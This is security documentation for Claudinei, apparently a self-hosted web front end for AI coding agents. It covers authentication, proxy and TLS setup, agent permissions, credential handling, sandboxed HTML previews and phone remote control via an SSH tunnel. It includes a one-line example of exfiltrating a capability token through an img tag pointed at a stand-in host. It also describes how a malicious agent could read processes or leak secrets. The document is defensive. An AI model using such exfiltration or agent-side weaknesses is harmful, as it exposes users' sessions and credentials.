# Security

By default Claudinei listens on **`127.0.0.1` only** — nothing is exposed to the
network. This page covers what changes when you open it up: logins and users, LAN
exposure, HTTPS (served directly or by a reverse proxy) and how rendered HTML previews
are isolated. The related flags and variables are listed in
[Configuration](configuration.md).

## Multi-user authentication

The first time you open **http://127.0.0.1:9105** you get a **Create master account** screen — pick a username and password and you become the first admin. This setup screen only works from **localhost**; it won't render if you're already being reached over the LAN.

From then on, **every access requires login** — localhost included. The session lives in an `httpOnly` cookie that lasts **7 days**; close the tab, come back later, and you're still in.

### Exposing on the LAN

Once at least one user exists, `--host 0.0.0.0` works **without** `--insecure` — remote visitors land on the login screen instead of a bare shell:

```bash
npm start -- --host 0.0.0.0                 # auth is configured → visitors get the login screen
npm start -- --host 0.0.0.0 --insecure      # skip auth on purpose (trusted network only, at your own risk)
```

With **zero** users configured, `--host 0.0.0.0` **without** `--insecure` is refused at boot — the server won't start at all, so you can't accidentally expose an unauthenticated instance. `--insecure` still exists for that case, if you really want to skip auth.

### Administration

The **👤** menu (sidebar) gives admins:

- **Manage users** — create, edit and delete users; toggle the **admin** flag; restrict each non-admin user to specific terminals (per-terminal access). Non-admin users only see the terminals they've been granted, and don't see **+ Terminal**, **Usage** or filesystem browsing.
- **Revoke all sessions** — bumps every user's token version, sending every logged-in browser (including yours) back to the login screen.
- **Automatic lockout** — 5 failed login attempts on an account locks it for **15 minutes**.

Accounts can also be limited to certain days and hours — see
[Access by days and hours](user-access-hours.md).

### Change password

Any user can change their own password from the **👤** menu. This invalidates that user's other sessions — other browsers/devices logged in as that user are signed out right away.

### Forgot the master password?

Stop the server and clear the users table:

```bash
sqlite3 ~/.claudinei/claudinei.db "DELETE FROM users;"
```

The next access from `localhost` shows **Create master account** again.

## HTTPS served by Claudinei itself (optional)

Point it at a certificate and it speaks TLS directly — no proxy in the middle:

```bash
claudinei --tls-cert /etc/ssl/claudinei/cert.pem --tls-key /etc/ssl/claudinei/key.pem
```

In a systemd unit, the environment variables are usually handier:

```ini
Environment=CLAUDINEI_TLS_CERT=/etc/ssl/claudinei/cert.pem
Environment=CLAUDINEI_TLS_KEY=/etc/ssl/claudinei/key.pem
```

**Off by default** — running on localhost shouldn't require a certificate. Give
both files and it starts on `https://`; give neither and nothing changes. Give
only one and it **refuses to start**: silently falling back to HTTP would leave
you believing you're encrypted when you're not.

The browser side needs no change — the app already picks `wss://` for its
WebSockets when the page is HTTPS, so chat and terminals follow along.

> **This is usually the better option here, and not just for convenience.** With a
> reverse proxy, every request arrives from `127.0.0.1`, so the server can no
> longer tell you-at-the-keyboard from a stranger on the internet — which is why
> `--behind-proxy` has to switch off "open folder", VS Code, `!` commands and
> Actions *for everyone*. Serving TLS here keeps the real client IP, so those keep
> working for you locally while remote users stay locked out of them.
>
> What a proxy still does better: **renewing certificates**. Caddy handles Let's
> Encrypt on its own; Claudinei only reads the files you point it at, so plan a
> `certbot` (or similar) renewal plus a restart.

## Behind a reverse proxy — use `--behind-proxy`

If you put nginx/Caddy in front (the usual way to add HTTPS), **turn this on**:

```bash
claudinei --behind-proxy          # or: CLAUDINEI_TRUSTED_PROXY=1
```

Without it there is a real hole, and it is not subtle. Several privileged
routes — creating the **first admin**, opening a folder / VS Code / your terminal,
`!` shell commands, and running **Actions** — are allowed only for requests
coming from the server's own machine, decided by the socket's peer IP. With a
proxy in front, the peer is *the proxy*, on `127.0.0.1`. So **every request from
the internet looks local**, and those routes open up to anyone who reaches the
proxy.

With the flag on, loopback stops counting as proof of "the owner at the keyboard":
those routes are refused for everyone, the session cookie gains `Secure`, and HSTS
is sent. Chat and terminals keep working normally — they're behind login + RBAC.

The proxy must pass the browser's host along: either keep the original `Host`
(nginx: `proxy_set_header Host $host;`) or send `X-Forwarded-Host`. Claudinei only
accepts WebSockets and writes to `/api` whose `Origin` matches that host, so with
nginx's default (`Host $proxy_host`, no `X-Forwarded-Host`) every write is refused.

> **Create the first admin *before* enabling it.** With the flag on, the setup
> screen is blocked for everyone (that's the point) — so run once without it, on
> localhost, create your admin, then restart with the proxy. The server warns at
> boot if it starts with the flag and zero users.

## ⚠️ Plain HTTP by default

Unless you give it a certificate ([above](#https-served-by-claudinei-itself-optional)),
the app speaks plain HTTP — over the LAN, the password and the session cookie travel
**in cleartext**. Fine for a quick session on a trusted home network; for anything more
serious, serve HTTPS directly or put a **reverse proxy with HTTPS** (nginx, Caddy, …) in
front of Claudinei — and remember [`--behind-proxy`](#behind-a-reverse-proxy--use---behind-proxy).

For a tool that is effectively *shell as a service*, the calmest option is not a
public port at all: **Tailscale/WireGuard** gives you remote access without
exposing anything to the internet.

## Agent permissions

Claude Code can ask for approval through chat cards outside bypass mode. Kimi and
OpenCode run unattended by default. In prompting mode OpenCode asks for
shell and edit operations. Session approvals stay in Claudinei memory. The
local HTTP channel uses a per-process password. Processes running as the
same operating-system user may have access to its environment. Codex keeps its full-access default for existing installations.
Set `CLAUDINEI_CODEX_SANDBOX=read-only` or `workspace-write` for more restrictive
shell execution. Per-folder overrides use `CLAUDINEI_CODEX_PROJECT_SANDBOX` in
[Configuration](configuration.md). They apply to new and resumed Codex processes,
including terminal mode. Read-only side conversations retain their restriction.
Treat MCP integrations and other engines separately. A shell profile alone cannot
provide isolation between operating system users.

On Unix, startup restricts the default data and upload directories to their owner
(0700) and the default database and its WAL and SHM files to 0600. New uploads use
0600. Administrators manage custom storage directories and Windows ACLs separately.

## Private credential cards

An administrator approves a specific operation over HTTPS or trusted loopback.
The phone grant cannot approve it. Agents request an operation, never a secret
value. Enter values and vault references only in the card. Do not put them in
arguments, labels, URLs or task descriptions. The metadata detector is heuristic.

Ordinary child environments omit 1Password service and Connect settings,
session variables, Claudinei vault settings, service tokens and private key
paths. Engine logins, proxies and explicit Hermes configuration remain available.
Private commands start with a minimal environment, a terminal marker and the
approved fields. Input can also arrive on stdin or through a temporary 0600 file.
The server removes the file when the command finishes and kills its process group
on cancellation, timeout, session end or orderly shutdown. An abrupt system or
server failure can leave a file or process behind. Check the host before retrying.

**Approving a command means trusting that command.** Service and agents run as
the same OS user. A malicious agent with shell access can inspect other processes,
change a script or deliberately transmit data. Repeated permission binds the
arguments, resolved working directory, timeout and field bindings. It also
checks SHA-256 for regular project files directly addressed by the arguments.
This check cannot prevent concurrent replacement after validation. It does not
inspect shell code, interpreter dependencies or executables outside the project. Values
remain in server memory during the permission window. Revocation stops reuse,
not actions already performed.

The command inherits the system user's home, account names, temporary directory,
runtime directory and SSH agent socket when available. Review access to existing
logins before approving. On Linux an execution marker helps terminate detached
descendants. A process that removes it may survive. The server stops waiting for
open pipes 200 ms after the leader exits and warns on forced closure.

The output filter checks raw values, meaningful lines, JSON escapes, common
percent encodings, hexadecimal and Base64 variants across chunk boundaries.
It covers embedded Base64 aligned at any byte, JSON string leaves, URL passwords
and environment assignments. Extracted parts require six characters. JSON keys
and the public service account type marker are excluded to preserve structure.
It cannot recognize arbitrary transformations. Treat returned output as
untrusted data. The service keeps at most 1,000 audit records including time,
administrator ID, project, tab, engine, checked argument list or repository,
field names, source types, result and duration. The audit excludes values, vault
references and process output. An interrupted execution leaves an uncertain
receipt. See the [operator guide](automacoes-e-credenciais.md).

### 1Password trust boundary

Only administrators can configure the provider or browse names. Use a trusted
binary and service PATH. The service passes a token only to the selected CLI
through its environment. Temporary settings and resolved values never go into
application storage. Named bindings persist their reference, label, name and
accepted fields in SQLite. References may expose sensitive item names. Prefer
IDs. A single read includes the reference in the CLI arguments. Multiple reads
use [inject](https://www.1password.dev/cli/reference/commands/inject) with a private
temporary template containing references and random delimiters only. The
resolved values travel through stdout. The CLI runs without a shell or its
cache, with a single 45-second deadline.

[Item details](https://www.1password.dev/cli/reference/management-commands/item)
can include values. The picker retains only names and identifiers for up to
five minutes. The CLI's raw JSON and error output stay out of API responses and
logs. The provider trusts the CLI to label metadata accurately. Administrators
share service settings. This integration has only been tested with a simulated
CLI, without a real 1Password account.

## Rendered HTML previews

Clicking an `.html` file opens the rendered **Page**, with **Source** one click
away. The page runs inside a `sandbox`ed iframe **without** `allow-same-origin`:
its scripts land on an opaque origin, so they can't read the session cookie or
storage, can't touch the app's DOM, and `connect-src 'none'` stops them from
calling anything with `fetch`/XHR. Scripts still run, which is what makes a real
page (galleries, filters) look like itself.

An opaque origin also sends no cookie — so the CSS and images that page loads
can't authenticate the usual way. The viewer mints a **capability URL** instead:
`/api/files/preview/<random token>/<real path>`, mirroring the real directory
layout so relative `src`/`href` resolve on their own. It is read-only, expires in
**10 minutes**, is confined to the project the file belongs to, is bound to the
address that requested it, and is the single route served without a session. It
grants nothing new: whoever minted it could already read those files.

Since that token rides in the URL, every subresource is pinned to the serving
origin — otherwise a single `<img src="https://elsewhere/?t=…">` would carry the
capability away. Practical consequence: **a page that pulls CSS, fonts or
scripts from a CDN renders without them.** Local assets are unaffected.

## Temporary phone control

An administrator can open **⋯ → Remote control**, select active agent chats,
choose a duration from 1 hour to 30 days, and scan the QR code with a personal phone. The invitation
expires after five minutes or first use. Keep it private. One paired browser tab
per admin can switch chats, read recent text and send instructions. Reloading
the tab keeps its credential in session storage. Use **Leave** to revoke it.
Closing the tab alone leaves the grant active until it expires or is revoked.
The administrator can extend a paired grant from the computer. The new deadline
is measured from the time of confirmation. The phone cannot extend its own access.

The QR code needs a trusted HTTPS origin serving this instance, reachable from
the phone. Set `CLAUDINEI_REMOTE_ORIGIN` or enter it in the dialog. A loopback
address on a phone points to the phone itself. Keep the server on loopback and
use an authenticated private network with an HTTPS reverse proxy. For a dedicated
phone hostname, allow only GET /remote, static assets under /assets/ and POST
/api/remote/phone. Preserve Host and follow the proxy settings above. Do not log
the X-Remote-Token header or response bodies. Test connectivity over cellular
before leaving. Direct pairing leaves the network configuration unchanged. For a manual tunnel, see below.

Only the pairing endpoint accepts the invitation or the temporary token.
A phone can see up to 60 recent text messages per chat plus streamed text,
with long messages truncated to the last 16,000 characters. The phone can
answer agent questions, interrupt a turn (including its background tasks),
request context compaction and change the selected terminal's model, effort
and context cap where supported. Session settings can outlast the pairing.
The global auto-compaction threshold is read-only on the phone.

Tool permission requests stay local by default. An admin can explicitly enable
phone review when creating a new QR code. This exposes pending tool names and
arguments to the paired device and to any proxy terminating HTTPS. Only enable
it with a trusted proxy. The phone can deny a pending request or allow it once.
Requests exceeding 16,000 characters of formatted arguments require local review.
Existing pairings keep their original permission review setting across restarts.

Tool results, direct shell access and directory browsing remain unavailable. Tapping a project
file cited in a visible agent reply requests its contents using the paired token.
The server checks the project root, excludes hidden paths and selected sensitive
extensions, and caps each file at 12 MiB. A cited file may still contain private
information. The viewer treats HTML as source and never runs scripts from a file.
Links to external sites require confirmation.

Dictation records up to three minutes of mono PCM at 16 kHz. Stopping sends the
audio in blocks over the same POST endpoint. Each request fits the default
64 KiB proxy limit. The computer transcribes the temporary WAV locally and
removes it after transcription. The phone shows an editable draft. Only tapping
Send delivers the text to the agent. A trusted VPS terminates TLS and can see
the audio, files and messages passing through it. The selected
agents retain their existing host, tool and delegation privileges. Limiting
the chat list does not sandbox those agents. Use a trusted device.

Remove a single chat or end access from the same menu. Replacing a live
session or revoking account sessions invalidates
the corresponding access. Revocation prevents further requests. Instructions
already sent continue running, and text already delivered cannot be recalled.

### Optional SSH tunnel through a VPS

**Off by default.** Only an administrator starts a new tunnel. After a restart
or upgrade, a previously paired tunnel can reconnect for the remaining time.
SQLite stores a token verifier, the original deadline, account version, exact
session and conversation identifiers, project paths and a tunnel configuration
fingerprint. It does not store the QR secret or phone bearer. The startup check
drops expired, revoked or changed grants and skips chats without a persistent
conversation ID. It waits for normal terminal recovery before attempting to
revive the exact conversations. Direct pairings stay direct. Keep the browser
tab open during an upgrade. An unpaired invitation will not survive a restart.
The first upgrade from an in-memory-only version needs a new pairing. A status check, direct
pairing, or reopening the dialog never starts SSH. There is one tunnel slot per
instance. Select all the desired chats together. To change the selection beyond
removing chats, end the grant and start a new one.

#### Set up your own VPS

Each installation starts without a provider, domain or client key. Choose
**Settings → Remote control** (also accessible from the terminal menu) as an admin on localhost, without a
reverse proxy. This wizard requires the built web app, a Linux host with
OpenSSH client tools and setpriv, and a persistent database. You can save a
profile before selecting an active chat.

1. Point a dedicated DNS name at **your own VPS**. Use DNS only if your DNS
   provider's proxy does not support the selected HTTPS port. Enter the VPS
   SSH hostname or IPv4 address, SSH port and the phone DNS name.
2. Generate a dedicated Ed25519 key. Download and review the two scripts,
   then transfer them to your VPS using a trusted administrative connection.
   The SSH script contains the client public key. The HTTPS script contains
   the phone hostname. The private key stays on the Claudinei host.
3. On a Debian or Ubuntu VPS with systemd, OpenSSH server, Apache, Certbot,
   OpenSSL, curl and iproute2, run `sudo bash claudinei-ssh.sh` once. It
   adds a restricted `claudinei-tunnel` user, validates and reloads sshd,
   and prints the Ed25519 **server** public key. Verify that line using the
   VPS provider's trusted console. You can retrieve it again with
   `cut -d' ' -f1,2 /etc/ssh/ssh_host_ed25519_key.pub`.
4. Run `sudo bash claudinei-https.sh` on the VPS. The script uses an existing
   certificate for the domain or requests one through Certbot standalone,
   which needs public TCP port 80 free for issuance and renewal. The script
   installs an independent Apache service and a renewal hook. Allow the
   printed HTTPS port through the firewall (first free of 9443, 10443,
   11443, 12443, 13443). Keep 19105 private. The proxy can start at boot
   and normally responds with HTTP 503 on `/remote/check` while SSH is off.
5. Paste the verified server public key, enter the selected HTTPS port and
   choose **Save without starting**. This validates local fields and files.
   Use **Test HTTPS without opening a tunnel** to check the public endpoint.
   Only explicit activation starts SSH and verifies the full route.

The scripts expect a fresh setup and stop if the account or service files
already exist. To use an existing proxy, authorize the generated public key
on the dedicated account and use the proxy rules below. In the wizard, the
account is always `claudinei-tunnel` and the reverse port is always 19105.

The local database stores each admin's profile. Older profiles move to the
database when saved. Generated SSH keys remain under `<database path>.remote/<user id>/`.
Protect this directory like the database. Deleting a profile removes its
local key and configuration. Remove the corresponding VPS authorization
separately when retiring access. To re-pair after deleting the key, replace
the authorized public key on the VPS, preserving its restrictions.

#### Service-managed setup

For custom users, ports or keys, use environment variables. A service-managed
tunnel supplies the initial values for its designated admin (`CLAUDINEI_REMOTE_OWNER_ID`,
default user ID 1). Other admins can configure their own profiles. Saving in the
UI overrides the server settings and reuses the service's SSH identity.
Forgetting the server disables that fallback and leaves the original key intact. Only one tunnel may run at a time.

Use a dedicated HTTPS hostname pointing at a VPS you trust. Its proxy terminates
TLS and can see chat messages and tokens. Keep request headers and bodies out of
logs. Configure a dedicated, unprivileged SSH account with a pinned host key
(verify the fingerprint separately) and its own client key. For OpenSSH on the
VPS, a sample sshd configuration for this account is

```text
Match User claudinei-tunnel
    AuthenticationMethods publickey
    AllowTcpForwarding remote
    PermitListen 127.0.0.1:19105
    GatewayPorts no
    AllowStreamLocalForwarding no
    AllowAgentForwarding no
    X11Forwarding no
    PermitTTY no
    MaxSessions 0
Match all
```

Validate the SSH configuration before reloading it. Keep port 19105 private.
For example, on a dedicated Caddy hostname with a valid certificate

```caddyfile
phone.example.org {
    @phone path /remote /remote/check /assets/* /api/remote/phone
    handle @phone {
        reverse_proxy 127.0.0.1:19105
    }
    handle {
        respond 404
    }
}
```

Preserve the public Host header. On the Claudinei machine, set the following
service environment variables, replacing the example host and absolute path.

```ini
CLAUDINEI_REMOTE_ORIGIN=https://phone.example.org
CLAUDINEI_REMOTE_SSH=claudinei-tunnel@vps.example.org
CLAUDINEI_REMOTE_KEY=/home/operator/.ssh/claudinei_tunnel
CLAUDINEI_REMOTE_SSH_PORT=22
CLAUDINEI_REMOTE_VPS_PORT=19105
```

The Linux service uses /usr/bin/setpriv and /usr/bin/ssh with an explicit key,
strict known_hosts checking, no SSH config inheritance and no password prompt.
SSH forwards to a temporary loopback-only listener serving the phone routes.
The main UI and its API remain separate. A fresh challenge at /remote/check
verifies the complete HTTPS path before the QR code is shown. The grant ends on
SSH loss during use, failed restoration after bounded retries, revocation,
expiry or removal of the last session. Idle cleanup runs every 15 seconds. Each request also checks
expiry. To reconnect after SSH exits, explicitly start a new tunnel.

### Limite do OpenCode local

O OpenCode recebe a senha temporária do servidor local em `OPENCODE_SERVER_PASSWORD`.
Os comandos que o próprio OpenCode executa podem herdar essa variável e obter
controle da sessão. Um complemento que altera o ambiente do shell não garante
a remoção em todas as ferramentas. Autorize comandos apenas em projetos
confiáveis. A confirmação de ferramentas não isola processos do mesmo usuário.
